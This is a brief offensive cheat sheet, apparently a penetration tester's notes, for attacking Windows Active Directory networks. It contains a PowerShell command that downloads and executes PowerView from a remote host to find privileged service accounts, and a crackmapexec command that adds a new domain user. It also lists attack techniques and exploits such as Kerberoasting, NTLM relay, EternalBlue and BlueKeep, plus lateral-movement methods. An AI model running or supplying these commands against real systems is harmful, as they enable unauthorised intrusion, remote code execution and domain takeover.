Commands , Cheat-sheets, Techniques, and Baselines stuff  

**Privileged Service Account Query **  
IEX (New-Object Net.WebClient).DownloadString("http://10.0.0.0:8000/PowerView.ps1"); $m = Get-DomainUser -SPN | ?{$_.memberof -match 'Domain Admins'} ; 

**Attack/Exploit/Technique**   
Local Admin Account Reuse  
NTLM Relay  
Name Service Poisoning  
Eternal Red/SambaCry  
IPv6 Enabled  
Anonymous LDAP  
Search Directories For Passwords  
Search GPP for Passwords  
Review Web Services for Default Passwords  
Kerberoasting  
Constrained Delegation  
BloodHound  

**accomplished with msf**  
Eternal Blue  
Anonymous SMB  
Anonymous NFS  
Anonymous FTP  
Dangerous HTTP Methods  
WebDav Enabled  
SNMP Public Strings  
Default FTP , SSH, Telnet  
Bluekeep  

**creating domain admin**  
crackmapexec -d '' -u '' -p '' -X "net user /add username2019 'passwordsandthings'" /domain 10.0.0.0  

**lateral movements**  
DCOM  
WMI  
PSexec  

**Share Enumeration**  
Sharesearch  
msf  
smbclient  
smbmap  
crackmapexec  
